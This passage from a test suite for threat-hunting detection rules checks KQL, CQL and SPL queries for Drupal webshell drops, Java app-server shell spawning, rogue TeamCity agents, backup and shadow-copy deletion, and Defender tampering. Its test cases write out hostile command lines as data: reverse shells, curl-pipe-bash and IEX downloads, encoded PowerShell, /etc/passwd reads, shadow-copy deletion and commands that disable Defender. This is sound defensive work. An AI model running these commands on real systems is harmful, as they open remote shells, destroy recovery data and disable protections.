        ("w3wp.exe", r"C:\inetpub\drupal\sites\default\files\php\twig\abc\xyz.php", "", None),
        ("php-fpm8.2", "/var/www/html/sites/default/files/image.png", "", None),
        ("apache2", "/var/www/html/sites/default/files/.htaccess", "", None),
        ("php", "/var/www/html/vendor/a/b/src/C.php", "php /usr/local/bin/composer install --no-dev", None),
        ("explorer.exe", r"C:\inetpub\drupal\x.php", "", None),
        ("vim", "/var/www/html/sites/default/settings.php", "", None),
    ]
    for proc, path, cmd, want in cases:
        got = drupal_kql(proc, path, cmd)
        assert (got is None) if want is None else (got and want in got), (proc, path, got, want)
    assert drupal_kql("php-fpm", "/var/www/html/x.php", action="FileDeleted") is None
    tmp = drupal_kql("php", "/tmp/x.php")
    assert "Review" in tmp and "docroot" not in tmp, tmp  # no folder test, so the label must not claim one


# ---------- Apache Roller CVE-2026-129448: Java app server spawning shells (CQL) ----------
WIN = "\\Device\\HarddiskVolume3\\Windows\\System32\\"
PS = WIN + "WindowsPowerShell\\v1.0\\powershell.exe"
JAVA_CASES = [
    # attack follow-up: must match with this label
    ("java", "/bin/bash", 'bash -c "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"', "Reverse Shell"),
    ("java", "/bin/sh", 'sh -c "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 203.0.113.9 443 >/tmp/f"', "Reverse Shell"),
    ("java", "/usr/bin/python3", "python3 -c 'import socket,os,pty;s=socket.socket();s.connect((\"203.0.113.9\",443));pty.spawn(\"sh\")'", "Reverse Shell"),
    ("tomcat9.exe", PS, "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA", "Encoded PowerShell"),
    ("java.exe", WIN + "cmd.exe", "cmd.exe /c powershell -EncodedCommand JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwA=", "Encoded PowerShell"),
    ("java", "/bin/sh", 'sh -c "curl -fsSL http://203.0.113.9/x.sh | bash"', "Download"),
    ("java", "/bin/sh", 'sh -c "wget -q -O /tmp/.x http://203.0.113.9/x && chmod +x /tmp/.x"', "Download"),
    ("java.exe", WIN + "cmd.exe", r"cmd /c certutil -urlcache -f http://203.0.113.9/a.exe C:\Windows\Temp\a.exe", "Download"),
    ("javaw.exe", PS, "powershell -c \"IEX (New-Object Net.WebClient).DownloadString('http://x/a')\"", "Download"),
    ("java", "/usr/bin/curl", "curl http://203.0.113.9/x -o /tmp/x", "Download"),
    ("java.exe", WIN + "cmd.exe", "cmd.exe /c whoami", "Recon"),
    ("java", "/bin/sh", 'sh -c "id;uname -a;hostname"', "Recon"),
    ("java", "/bin/bash", 'bash -c "hostname && cat /etc/passwd"', "Recon"),
    ("java.exe", WIN + "cmd.exe", 'cmd /c "hostname & ipconfig /all"', "Recon"),
    ("java", "/bin/sh", '/bin/sh -c "cd /tmp; id"', "Recon"),
    ("java", "/usr/bin/whoami", "whoami", "Recon"),
    ("java", "/bin/sh", 'sh -c "id;uname -a"', "Recon"),
    ("java", "/bin/sh", 'sh -c "cd /tmp && id && hostname"', "Recon"),
    ("java", "/usr/bin/nc", "nc -e /bin/sh 10.1.1.1 4444", "Reverse Shell"),
    ("java.exe", WIN + "ncat.exe", "ncat.exe -e cmd.exe 1.2.3.4 443", "Reverse Shell"),
    ("java", "/bin/sh", 'sh -c "nc -e /bin/sh 10.1.1.1 4444"', "Reverse Shell"),
    ("java", "/usr/bin/perl", "perl -e 'use Socket;$i=\"1.2.3.4\";socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));exec(\"/bin/sh -i\")'", "Reverse Shell"),
    ("java", "/usr/bin/perl", "perl -MIO::Socket -e '$c=new IO::Socket::INET(PeerAddr,\"1.2.3.4:443\");system$_ while<>;'", "Reverse Shell"),
    ("java", "/bin/sh", "sh -i >& /dev/udp/1.2.3.4/53 0>&1", "Reverse Shell"),
    ("java.exe", PS, 'powershell -enc "JABjAGwAaQBlAG4AdAAgAD0A"', "Encoded PowerShell"),
    ("java.exe", PS, "powershell /enc JABjAGwAaQBlAG4AdAAgAD0A", "Encoded PowerShell"),
    ("java.exe", PS, "powershell -ec JABjAGwAaQBlAG4AdAAgAD0A", "Encoded PowerShell"),
    ("java", "/bin/sh", 'sh -c "bash -i"', "Reverse Shell"),
    ("java.exe", PS, "powershell \u2013enc JABjAGwAaQBlAG4AdAAgAD0A", "Encoded PowerShell"),
    ("tomcat8.exe", WIN + "cmd.exe", "cmd /c net user", "Recon"),
    ("tomcat8.exe", WIN + "cmd.exe", "cmd /c net.exe user", "Recon"),
    ("java.exe", WIN + "net.exe", "net.exe user /domain", "Recon"),
    ("java.exe", WIN + "net1.exe", "net1 localgroup administrators", "Recon"),
    ("java.exe", WIN + "net.exe", r'"C:\Windows\System32\net.exe" user /domain', "Recon"),
    ("java.exe", WIN + "cmd.exe", r"cmd.exe /c whoami>C:\Windows\Temp\o.txt", "Recon"),
    ("java", "/bin/sh", 'sh -c "cat /etc/passwd>/tmp/o"', "Recon"),
    ("java", "/usr/bin/cat", "cat /etc/passwd", "Recon"),
    ("java", "/usr/bin/pwsh", "pwsh --enc JABjAGwAaQBlAG4AdAAgAD0A", "Encoded PowerShell"),
    ("java.exe", WIN + "cmd.exe", "cmd.exe /c powershell ^-enc JABjAGwAaQBlAG4AdAAgAD0A", "Encoded PowerShell"),
    ("java.exe", PS, "powershell -en JABjAGwAaQBlAG4AdAAgAD0A", "Encoded PowerShell"),
    ("java.exe", PS, 'powershell.exe "-enc" aABlAGwAbABvACAAdwBvAHIAbABkAA==', "Encoded PowerShell"),
    ("java.exe", PS, "powershell.exe '-EncodedCommand' aABlAGwAbABvACAAdwBvAHIAbABkAA==", "Encoded PowerShell"),
    ("java", "/bin/sh", 'sh -c "cd /tmp;id>/tmp/o"', "Recon"),
    ("java", "/bin/sh", 'sh -c "cd /tmp && id 2>&1"', "Recon"),
    ("java", "/bin/sh", 'sh -c "id>/tmp/o;ls"', "Recon"),
    ("java", "/bin/sh", 'sh -c "echo a|id>>~/x"', "Recon"),
    ("java", "/bin/sh", "sh -c \"cd /tmp;id>'/tmp/o'\"", "Recon"),
    ("java", "/bin/sh", "sh -c 'id > /tmp/o && cat /tmp/o'", "Recon"),
    # benign app-server / build activity: must NOT match
    ("java", "/bin/sh", "/bin/sh /opt/tomcat/bin/catalina.sh stop", None),
    ("java", "/bin/sh", "/bin/sh /opt/tomcat/bin/startup.sh", None),
    ("java", "/bin/sh", 'sh -c "ulimit -n"', None),
    ("java", "/bin/bash", 'bash -c "ps -p 1234"', None),
    ("java.exe", WIN + "cmd.exe", "cmd /c java -version", None),
    ("java", "/usr/bin/git", "git fetch --tags origin", None),
    ("java", "/bin/sh", "sh -c ./gradlew test", None),
    ("java.exe", WIN + "cmd.exe", 'cmd.exe /C "mvn -B clean install"', None),
    ("java", "/bin/bash", "bash /usr/share/elasticsearch/bin/elasticsearch-env", None),
    ("java", "/bin/sh", "/bin/sh /opt/kafka/bin/kafka-run-class.sh kafka.tools.GetOffsetShell", None),
    ("java", "/bin/hostname", "hostname", None),
    ("java", "/bin/sh", "sh -c hostname", None),
    ("java", "/bin/sh", 'sh -c "hostname -f"', None),
    ("java", "/bin/bash", 'bash -c "id -gn hdfs"', None),
    ("java", "/bin/bash", 'bash -c "id -gn hdfs&& id -Gn hdfs"', None),
    ("java", "/bin/bash", "bash -c \"id -gn 'yarn'; id -Gn 'yarn'\"", None),
    ("java", "/bin/sh", 'sh -c "id -g u; id -G u"', None),
    ("java.exe", PS, "powershell -File C:/deploy/deploy.ps1 -Environment ProductionWestEurope01", None),
    ("java", "/bin/sh", "/bin/sh -c ./deploy.sh -i inventory.ini", None),
    ("java", "/bin/bash", "bash -c /opt/app/bin/run.sh -i 30", None),
    ("java", "/bin/bash", 'bash -c "groups jenkins"', None),
    ("java.exe", PS, r"powershell -ExecutionPolicy Bypass -File C:\build\deploy.ps1", None),
    ("java", "/usr/bin/cat", "cat /etc/os-release", None),
    ("java", "/usr/bin/cat", "cat /proc/meminfo", None),
    ("java.exe", WIN + "net.exe", r"net.exe use Z: \\files01\share", None),
    ("java.exe", WIN + "net.exe", r'"C:\Windows\System32\net.exe" use Z: \\files01\share /user:corp\svc', None),
    ("java", "/usr/bin/pwsh", "pwsh /opt/build/sync.ps1 /var/www/site/en /var/www/backup/site/english", None),  # a folder, not a switch
    ("java.exe", WIN + "cmd.exe", "cmd /c net.exe start Spooler", None),
    ("java.exe", WIN + "cmd.exe", "cmd /c dotnet.exe user-secrets list", None),
    ("java.exe", WIN + "ipconfig.exe", "ipconfig /all", None),  # Java libraries read the MAC address this way
    ("java", "/usr/bin/uname", "uname -a", None),
    ("java", "/bin/sh", 'sh -c "cd /tmp; id -u"', None),  # id with switches is normal in Java libraries (known gap)
    ("java.exe", PS, "powershell -File C:/deploy/deploy.ps1 -en prod", None),
    ("java.exe", PS, 'powershell -File C:/deploy/deploy.ps1 "-en" prod', None),
    ("java", "/usr/bin/pwsh", 'pwsh /opt/build/sync.ps1 "/var/www/site/en" /var/www/backup/site/english', None),
    ("java", "/bin/sh", 'sh -c "hostname > /tmp/host"', None),
    ("java", "/bin/sh", 'sh -c "id 2>&1"', None),
    # SQL, not a redirect
    ("java", "/bin/sh", "sh -c \"mysql -e 'select 1 from t where id>5; select 2'\"", None),
    ("java", "/bin/sh", "sh -c \"mysqldump --where='id>100' db | gzip\"", None),
    ("java", "/bin/sh", "sh -c \"mysqldump --where='a=1 && id > 100' db\"", None),
    ("java", "/bin/sh", "sh -c \"psql -c 'select * from t where a || id > b'\"", None),
    ("java", "/bin/sh", "sh -c \"grep 'a|id>' f.xml\"", None),
    ("java", "/bin/sh", 'sh -c "sed s/<b;id>x/ f"', None),
    ("java", "/bin/sh", "sh -c \"grep -c 'id>' pom.xml | cat\"", None),
    ("explorer.exe", WIN + "cmd.exe", "cmd /c whoami", None),
    ("node", "/bin/sh", 'sh -c "curl http://203.0.113.9/x"', None),
]


def test_roller_cql_java_shell_spawn():
    for parent, image, cmd, want in JAVA_CASES:
        got = cql_label("cql/execution/java-appserver-shell-spawn.cql", parent, image, cmd)
        assert (got is None) if want is None else (got and want in got), (parent, cmd, got, want)


# ---------- JetBrains TeamCity CVE-2026-136858: rogue build-agent registration (SPL) ----------
def teamcity_spl(raw="", uri="", client=""):
    """Emulate the TeamCity SPL hunt: sig_* matches, log IP rex, known-agent IPs/CIDRs, then case() labels."""
    import ipaddress
    spl = _read("spl/initial-access/teamcity-rogue-agent-registration.spl")
    assert spl, "TeamCity SPL hunt missing"
    vals = {"_raw": raw, "full": uri}
    sig = {n: bool(re.search(py(rx), vals[f])) for n, f, rx in
           re.findall(r'eval (sig_\w+)=if\(match\((\w+), "((?:[^"\\]|\\.)*)"\)', spl)}
    if not client:
        m = re.search(py(re.search(r'rex field=_raw "(.*)"', spl).group(1)).replace("(?<", "(?P<"), raw)
        client = m.group(1) if m else ""
    ips = re.findall(r'"([^"]+)"', re.search(r"in\(client, ([^)]*)\)", spl).group(1))
    nets = re.findall(r'cidrmatch\("([^"]+)", client\)', spl)
    known = client in ips or any(client and ipaddress.ip_address(client) in ipaddress.ip_network(n) for n in nets)
    for name, need_unknown, label in re.findall(r'(sig_\w+)=1( AND known_agent=0)?, "([^"]+)"', spl):
        if sig.get(name) and not (need_unknown and known):
            return label, client
    return None, client


def test_teamcity_spl_token_mismatch():
    for line in ('[2026-12-03 10:01:02,123]   WARN -   jetbrains.buildServer.AGENT - Agent "build-01" tried to register with different authorization token, ip: 198.51.100.7',
                 "Agent registration refused: Different Authorization Token supplied (agent build-02, 198.51.100.8)"):
        label, client = teamcity_spl(raw=line)
        assert label and "token" in label.lower(), line
        assert client.startswith("198.51.100."), (line, client)
    for line in ("Agent build-01 registered, ip: 10.0.0.11", "Authorization token for agent build-01 is empty"):
        assert teamcity_spl(raw=line)[0] is None, line


def test_teamcity_spl_agent_requests():
    for uri, ip in (("/app/agents/v1/agents/register", "198.51.100.7"), ("/app/agents", "198.51.100.7"),
                    ("https://tc.example.com/app/agents/v1/commands/next", "203.0.113.5"), ("/APP/AGENTS/v1/x", "203.0.113.6"),
                    ("/app/agents;jsessionid=x/v1/register", "198.51.100.7"), ("//app/agents/v1/register", "198.51.100.7"),
                    ("/app//agents/v1/register", "198.51.100.7"), ("/teamcity/app/agents", "198.51.100.7"),
                    ("https://ci.example.com/TeamCity/app/agents/v1/register", "198.51.100.7")):
        label, _ = teamcity_spl(uri=uri, client=ip)
        assert label and "known" in label.lower(), (uri, label)
    for uri, ip in (("/app/agents/v1/commands/next", "10.0.0.11"), ("/app/agents/v1/agents/register", "10.20.30.44"),
                    ("/app/rest/agents", "198.51.100.7"), ("/app/agentsfoo", "198.51.100.7"), ("/login.html", "198.51.100.7"),
                    ("/teamcity/app/rest/agents", "198.51.100.7"), ("/docs/app/agents", "198.51.100.7")):
        assert teamcity_spl(uri=uri, client=ip)[0] is None, (uri, ip)


def test_spl_correlations_are_windowed_and_null_safe():
    # rows with no client must not be pooled as one "-" client, so fillnull comes after eventstats but before stats;
    # whole-window per-client correlation joins unrelated requests days apart.
    drupal = _read("spl/initial-access/drupal-fail2install-installer-reentry.spl")
    assert drupal.index("| eventstats") < drupal.index("| fillnull") < drupal.index("| stats")
    nemesiis = _read("spl/initial-access/nemesiis-iis-exploit-requests.spl")
    assert re.search(r"bin _time AS win span=\w+", nemesiis) and re.search(r"eventstats .* BY host, client, win\n", nemesiis)


def test_drupal_kql_has_device_allowlist():
    kql = _read("kql/persistence/drupal-webserver-php-drop.kql")
    assert "let ExcludedDevices" in kql and "in~ (ExcludedDevices)" in kql


# ---------- T1490 Inhibit System Recovery (KQL) ----------
RECOVERY_CASES = [  # (FileName, ProcessCommandLine, InitiatingProcessFileName, expected label substring or None)
    ("vssadmin.exe", "vssadmin.exe Delete Shadows /All /Quiet", "cmd.exe", "Shadow Copy Deletion"),
    ("cmd.exe", 'cmd.exe /c "C:\\Windows\\System32\\vssadmin.exe" delete shadows /for=c: /oldest', "evil.exe", "Shadow Copy Deletion"),
    ("WMIC.exe", "wmic shadowcopy delete /nointeractive", "cmd.exe", "Shadow Copy Deletion"),
    ("wmic.exe", "wmic.exe SHADOWCOPY where \"ID='{4B1C2F3A-0000-1111-2222-333344445555}'\" DELETE", "cmd.exe", "Shadow Copy Deletion"),
    ("powershell.exe", "powershell -c \"Get-WmiObject Win32_Shadowcopy | ForEach-Object {$_.Delete();}\"", "cmd.exe", "Shadow Copy Deletion"),
    ("pwsh.exe", "pwsh -c Get-CimInstance Win32_ShadowCopy | Remove-CimInstance", "explorer.exe", "Shadow Copy Deletion"),
    ("cmd.exe", "cmd /c echo delete shadows all | diskshadow", "evil.exe", "Shadow Copy Deletion"),
    ("vssadmin.exe", "vssadmin resize shadowstorage /for=c: /on=c: /maxsize=401MB", "cmd.exe", "Shadow Storage Shrunk"),
    ("vssadmin.exe", "VSSADMIN Resize ShadowStorage /For=D: /On=D: /MaxSize=320000", "cmd.exe", "Shadow Storage Shrunk"),
    ("bcdedit.exe", "bcdedit /set {default} recoveryenabled No", "cmd.exe", "Boot Recovery Disabled"),
    ("bcdedit.exe", 'bcdedit.exe /set "{default}" bootstatuspolicy IgnoreAllFailures', "powershell.exe", "Boot Recovery Disabled"),
    ("wbadmin.exe", "wbadmin delete catalog -quiet", "cmd.exe", "Backup Deletion"),
    ("WBADMIN.EXE", "wbadmin DELETE SYSTEMSTATEBACKUP -keepVersions:0", "cmd.exe", "Backup Deletion"),
    ("wbadmin.exe", "wbadmin delete backup -keepVersions:0 -quiet", "cmd.exe", "Backup Deletion"),
    # benign look-alikes
    ("vssadmin.exe", "vssadmin list shadows", "cmd.exe", None),
    ("vssadmin.exe", "vssadmin create shadow /for=C:", "cmd.exe", None),
    ("vssadmin.exe", "vssadmin resize shadowstorage /for=C: /on=D: /maxsize=UNBOUNDED", "mmc.exe", None),
    ("vssadmin.exe", "vssadmin resize shadowstorage /for=C: /on=C: /maxsize=20%", "cmd.exe", None),
    ("vssadmin.exe", "vssadmin resize shadowstorage /for=C: /on=D: /maxsize=50GB", "cmd.exe", None),
    ("bcdedit.exe", "bcdedit /enum", "cmd.exe", None),
    ("bcdedit.exe", "bcdedit /set {default} recoveryenabled yes", "cmd.exe", None),
    ("wbadmin.exe", "wbadmin start backup -backupTarget:E: -include:C: -quiet", "svchost.exe", None),
    ("wbadmin.exe", "wbadmin get versions", "cmd.exe", None),
    ("wmic.exe", "wmic shadowcopy list brief", "cmd.exe", None),
    ("wmic.exe", "wmic shadowcopy call create Volume=C:\\", "cmd.exe", None),
    ("powershell.exe", "powershell Get-CimInstance Win32_ShadowCopy | Select-Object ID", "cmd.exe", None),
    ("vssadmin.exe", "vssadmin delete shadows /for=c: /oldest", "VeeamAgent.exe", None),  # excluded backup parent
    ("powershell.exe", 'powershell -c "Get-WBBackupSet | Remove-WBBackupSet -Force"', "cmd.exe", "Backup Deletion"),
    ("powershell.exe", 'powershell -c "Get-WmiObject Win32_ShadowCopy | ForEach-Object Delete"', "cmd.exe", "Shadow Copy Deletion"),
    ("powershell.exe", "powershell gwmi win32_shadowcopy | % Delete", "cmd.exe", "Shadow Copy Deletion"),
    ("wbadmin.exe", "wbadmin delete systemstatebackup -keepVersions:0 -quiet", "cmd.exe", "Backup Deletion"),
    ("wbadmin.exe", "wbadmin delete systemstatebackup -keepVersions:3 -quiet", "taskeng.exe", None),  # retention job
    ("wbadmin.exe", "wbadmin delete backup -keepVersions:10 -quiet", "taskeng.exe", None),
    ("bcdedit.exe", "bcdedit -set {default} recoveryenabled no", "cmd.exe", "Boot Recovery Disabled"),
    ("bcdedit.exe", "bcdedit.exe -set {default} bootstatuspolicy ignoreallfailures", "cmd.exe", "Boot Recovery Disabled"),
    ("cmd.exe", "cmd.exe /c bcdedit/set {default} recoveryenabled no", "evil.exe", "Boot Recovery Disabled"),
    ("vssadmin.exe", "vssadmin resize shadowstorage /for=c: /on=c: /maxsize=419430400", "cmd.exe", "Shadow Storage Shrunk"),
    ("vssadmin.exe", "vssadmin resize shadowstorage /for=D: /on=D: /maxsize=107374182400", "cmd.exe", None),  # 100 GB in bytes
    ("vssadmin.exe", "vssadmin resize shadowstorage /for=D: /on=D: /maxsize=51200MB", "cmd.exe", None),  # 50 GB in MB
    ("wbadmin.exe", "wbadmin delete systemstatebackup -deleteOldest -quiet", "taskeng.exe", None),  # retention job
    ("vssadmin.exe", "vssadmin delete shadowstorage /for=C: /on=C: /quiet", "cmd.exe", "Shadow Copy Deletion"),
    ("vssadmin.exe", "vssadmin list shadowstorage", "cmd.exe", None),
    ("bcdedit.exe", "bcdedit /set {default} bootstatuspolicy IgnoreBootFailures", "cmd.exe", "Boot Recovery Disabled"),
    ("bcdedit.exe", 'bcdedit /set {default} recoveryenabled "No"', "cmd.exe", "Boot Recovery Disabled"),
    ("bcdedit.exe", "bcdedit /set {default} bootstatuspolicy DisplayAllFailures", "cmd.exe", None),
    ("powershell.exe", 'powershell.exe -NoProfile -Command "$t = New-WBBackupTarget -VolumePath E:; Remove-WBBackupSet -BackupTarget $t -KeepVersions 7 -Force"', "taskeng.exe", None),  # retention job
    ("powershell.exe", 'powershell -c "Remove-WBBackupSet -KeepVersions 0 -Force"', "cmd.exe", "Backup Deletion"),
    # a retention job in the same line must not hide a catalog deletion
    ("powershell.exe", 'powershell -c "Remove-WBBackupSet -KeepVersions 1; Remove-WBCatalog"', "cmd.exe", "Backup Deletion"),
    ("cmd.exe", "cmd /c wbadmin delete backup -keepVersions:1 & wbadmin delete catalog -quiet", "evil.exe", "Backup Deletion"),
    ("powershell.exe", 'powershell -c "Remove-WBBackupSet -KeepVersions 1; Get-WBSummary"', "taskeng.exe", None),
]


def recovery_kql(proc, cmd, parent):
    kql = _read("kql/impact/inhibit-system-recovery.kql")
    assert kql, "Inhibit System Recovery KQL hunt missing"
    if proc.lower() not in _kql_list(kql, "RecoveryProcs") or parent.lower() in _kql_list(kql, "ExcludedParents"):
        return None
    labels = re.findall(r'ProcessCommandLine matches regex @"([^"]+)", "([^"]+)"', kql)
    assert labels, "no case() labels parsed"
    label = next((label for rx_, label in labels if re.search(rx_, cmd)), None)
    drops = re.findall(r'where not\(Signal == "([^"]+)" and ProcessCommandLine matches regex @"([^"]+)"(?: and not\(ProcessCommandLine matches regex @"([^"]+)"\))?\)', kql)
    assert drops, "retention exclusion not parsed"
    for sig, rx_, unless in drops:
        if label == sig and re.search(rx_, cmd) and not (unless and re.search(unless, cmd)):
            return None
    return label


def test_recovery_kql_labels():
    for proc, cmd, parent, want in RECOVERY_CASES:
        got = recovery_kql(proc, cmd, parent)
        assert (got is None) if want is None else (got and want in got), (cmd, got, want)


def test_recovery_kql_escalates_on_two_labels():
    kql = _read("kql/impact/inhibit-system-recovery.kql")
    assert "bin(Timestamp, BurstWindow)" in kql and 'iff(SignalCount >= 2, "critical", "high")' in kql


# ---------- T1562.001 Defender tampering (CQL) ----------
SYS32 = r"\Device\HarddiskVolume3\Windows\System32" + "\\"
PS = SYS32 + r"WindowsPowerShell\v1.0\powershell.exe"
MPCMD = r"\Device\HarddiskVolume3\Program Files\Windows Defender\MpCmdRun.exe"
DEFENDER_CASES = [  # (image, CommandLine, expected label substring or None)
    (PS, "powershell Set-MpPreference -DisableRealtimeMonitoring $true", "Protection Disabled"),
    (PS, "powershell.exe -c \"Set-MpPreference -DisableRealtimeMonitoring 1\"", "Protection Disabled"),
    (PS, "powershell set-mppreference -drtm $True -dbm $true", "Protection Disabled"),
    (PS, "powershell Set-MpPreference -DisableRealtimeMonitoring:$true", "Protection Disabled"),
    (r"C:\Program Files\PowerShell\7\pwsh.exe", "pwsh -c Set-MpPreference -DisableBehaviorMonitoring $true", "Protection Disabled"),
    (PS, "powershell Set-MpPreference -DisableIOAVProtection $true", "Protection Disabled"),
    (PS, "powershell Set-MpPreference -DisableScriptScanning 1", "Protection Disabled"),
    (PS, "powershell Set-MpPreference -DisableBlockAtFirstSeen $true", "Protection Disabled"),
    (PS, "powershell Set-MpPreference -MAPSReporting 0", "Protection Disabled"),
    (PS, "powershell Set-MpPreference -SubmitSamplesConsent NeverSend", "Protection Disabled"),
    (PS, "powershell Set-MpPreference -SubmitSamplesConsent 2", "Protection Disabled"),
    (PS, "powershell Add-MpPreference -ExclusionPath 'C:\\'", "Broad or User-Writable Exclusion"),
    (PS, 'powershell Add-MpPreference -ExclusionPath "C:\\Users\\Public\\Downloads"', "Broad or User-Writable Exclusion"),
    (PS, "powershell Add-MpPreference -ExclusionPath $env:TEMP", "Broad or User-Writable Exclusion"),
    (PS, "powershell Add-MpPreference -ExclusionExtension .exe", "Broad or User-Writable Exclusion"),
    (PS, "powershell Add-MpPreference -ExclusionExtension \"ps1\"", "Broad or User-Writable Exclusion"),
    (PS, r"powershell Add-MpPreference -ExclusionProcess C:\ProgramData\svc\upd.exe", "Broad or User-Writable Exclusion"),
    (PS, r"powershell Add-MpPreference -ExclusionPath D:\Builds\agent", "Defender Exclusion Added"),
    (SYS32 + "sc.exe", "sc stop WinDefend", "WinDefend Service"),
    (SYS32 + "sc.exe", "sc.exe config WinDefend start= disabled", "WinDefend Service"),
    (SYS32 + "net.exe", "net stop \"WinDefend\"", "WinDefend Service"),
    (SYS32 + "net1.exe", "C:\\Windows\\system32\\net1 stop windefend", "WinDefend Service"),
    (SYS32 + "reg.exe", 'reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender" /v DisableAntiSpyware /t REG_DWORD /d 1 /f', "Policy Registry"),
    (SYS32 + "reg.exe", 'reg.exe ADD "HKLM\\Software\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection" /v DisableRealtimeMonitoring /t REG_DWORD /d 1 /f', "Policy Registry"),
    (MPCMD, '"C:\\Program Files\\Windows Defender\\MpCmdRun.exe" -RemoveDefinitions -All', "Definitions Removed"),
    (SYS32 + "reg.exe", 'reg add "HKLM\\SYSTEM\\CurrentControlSet\\Services\\WinDefend" /v Start /t REG_DWORD /d 4 /f', "WinDefend Service"),
    (PS, "powershell Set-ItemProperty -Path 'HKLM:\\SYSTEM\\CurrentControlSet\\Services\\WinDefend' -Name Start -Value 4", "WinDefend Service"),
    (PS, 'powershell -c "Get-Service WinDefend | Stop-Service -Force"', "WinDefend Service"),
    (PS, "powershell gsv windefend | spsv -Force", "WinDefend Service"),
    (PS, "powershell Get-Service WinDefend | Set-Service -StartupType Disabled", "WinDefend Service"),
    (PS, "powershell Invoke-CimMethod -Namespace root/Microsoft/Windows/Defender -ClassName MSFT_MpPreference -MethodName Add -Arguments @{ExclusionPath=@('C:\\')}", "MSFT_MpPreference"),
    (PS, "powershell Invoke-CimMethod -Namespace root/Microsoft/Windows/Defender -ClassName MSFT_MpPreference -MethodName Set -Arguments @{DisableRealtimeMonitoring=$true}", "MSFT_MpPreference"),
    (SYS32 + "net.exe", 'net stop "Microsoft Defender Antivirus Service"', "WinDefend Service"),
    (SYS32 + "net.exe", 'net stop "Windows Defender Antivirus Service"', "WinDefend Service"),
    (PS, 'powershell Stop-Service -DisplayName "Microsoft Defender Antivirus Service" -Force', "WinDefend Service"),
    (PS, "powershell Set-MpPreference \u2013DisableRealtimeMonitoring $true", "Protection Disabled"),  # en dash
    (PS, "powershell Add-MpPreference \u2014ExclusionPath C:\\", "Broad or User-Writable Exclusion"),  # em dash
    (PS, "powershell Add-MpPreference \u2015ExclusionPath D:\\Builds\\agent", "Defender Exclusion Added"),  # horizontal bar
    (PS, "powershell Set-ItemProperty 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows Defender' -Name DisableAntiSpyware 1", "Policy Registry"),
    (PS, "powershell sp 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows Defender' DisableAntiSpyware 1", "Policy Registry"),
    (PS, "powershell Set-ItemProperty 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection' -Name DisableScanOnRealtimeEnable -Value 1", "Policy Registry"),
    (PS, "powershell Set-ItemProperty -Path 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows Defender' -Name DisableAntiSpyware -Value 1", "Policy Registry"),
    (PS, "powershell Add-MpPreference -ExclusionPath 'D:\\SQLData'; Write-Output 'Defender exclusion added: D:\\SQLData'", "Defender Exclusion Added"),
    (PS, "powershell Add-MpPreference -ExclusionPath 'D:\\Apps\\Agent'; Remove-Item $env:TEMP\\agent_setup -Recurse -Force", "Defender Exclusion Added"),
    (PS, "powershell.exe Set-Service -StartupType Disabled -Name WinDefend", "WinDefend Service"),
    (PS, "powershell.exe Set-ItemProperty -Path HKLM:\\SYSTEM\\CurrentControlSet\\Services\\WinDefend -Value 4 -Name Start", "WinDefend Service"),
    (PS, "powershell.exe Set-ItemProperty -Path 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows Defender' -Value 1 -Name DisableAntiSpyware", "Policy Registry"),
    (PS, "powershell.exe Set-MpPreference -HighThreatDefaultAction 6 -SevereThreatDefaultAction 6 -ModerateThreatDefaultAction 6 -LowThreatDefaultAction 6 -Force", "Protection Disabled"),
    (PS, "powershell Set-MpPreference -SevereThreatDefaultAction NoAction", "Protection Disabled"),
    (PS, "powershell Add-MpPreference -ExclusionPath 'D:\\SQLData'; Remove-MpPreference -ExclusionExtension '.exe'", "Defender Exclusion Added"),
    (PS, "powershell Set-MpPreference -SevereThreatDefaultAction Quarantine", None),
    (PS, "powershell.exe Set-ItemProperty -Path 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows Defender' -Value 0 -Name DisableAntiSpyware", None),
    (PS, "powershell Set-ItemProperty -Path HKLM:\\SYSTEM\\CurrentControlSet\\Services\\WinDefend -Name Start -Value 2; Set-ItemProperty -Path HKLM:\\SYSTEM\\CurrentControlSet\\Services\\Spooler -Name Start -Value 4", None),
    (PS, "powershell Set-MpPreference -PUAProtection Enabled; Remove-MpPreference -ExclusionPath 'C:\\Temp'", None),
    (PS, "powershell -c $p = Get-CimInstance -Namespace root/Microsoft/Windows/Defender -ClassName MSFT_MpPreference; $exclusionPaths = $p.ExclusionPath; $exclusionPaths | Out-File C:\\ProgramData\\inv\\defender.txt", None),
    (PS, "powershell Invoke-CimMethod -Namespace root/Microsoft/Windows/Defender -ClassName MSFT_MpPreference -MethodName Remove -Arguments @{ExclusionPath=@('C:\\Temp')}", None),
    # benign look-alikes
    (PS, "powershell.exe -ExecutionPolicy Bypass -Command \"Set-ItemProperty -Path 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows Defender' -Name DisableAntiSpyware -Value 0; Set-ItemProperty -Path 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows Defender' -Name PUAProtection -Value 1\"", None),
    (PS, "powershell reg add 'HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender' /v DisableAntiSpyware /t REG_DWORD /d 0 /f; reg add 'HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\MpEngine' /v MpEnablePus /t REG_DWORD /d 1 /f", None),
    (PS, 'powershell.exe -Command "Stop-Service -Name wuauserv -Force; Start-Service WinDefend"', None),
    (PS, "powershell Invoke-CimMethod -ClassName MSFT_MpPreference -MethodName Set -Arguments @{DisableRealtimeMonitoring=$false}", None),
    (PS, "powershell Get-CimInstance -Namespace root/Microsoft/Windows/Defender -ClassName MSFT_MpPreference", None),
    (SYS32 + "reg.exe", 'reg add "HKLM\\SYSTEM\\CurrentControlSet\\Services\\WinDefend" /v Start /t REG_DWORD /d 2 /f', None),
    (PS, "powershell Get-Service WinDefend | Start-Service", None),
    (PS, "powershell Get-MpPreference", None),
    (PS, "powershell Set-MpPreference -DisableRealtimeMonitoring $false", None),
